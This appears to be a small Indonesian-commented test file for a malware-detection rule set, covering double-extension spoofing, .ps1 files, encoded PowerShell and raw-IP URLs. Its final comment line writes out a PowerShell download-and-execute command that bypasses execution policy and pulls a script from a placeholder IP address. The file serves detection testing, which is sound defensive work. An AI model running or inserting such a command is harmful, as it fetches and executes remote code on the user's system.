# FILE UJI SIMULASI SENTINELGUARD (AMAN - BUKAN MALWARE ASLI)
# File ini hanya berisi teks contoh untuk menguji deteksi Rule-Base:
# - META-201 (Double Extension Spoofing: .pdf.ps1)
# - META-202 (Ekstensi berisiko: .ps1)
# - SCR-101 (Pola PowerShell -EncodedCommand / DownloadString)
# - URL-401 (Pola URL berbasis IP langsung)
#
# Contoh pola (dalam komentar, tidak dieksekusi):
# powershell.exe -NoP -ExecutionPolicy Bypass -EncodedCommand dGVzdA== ; IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.42/test.txt")

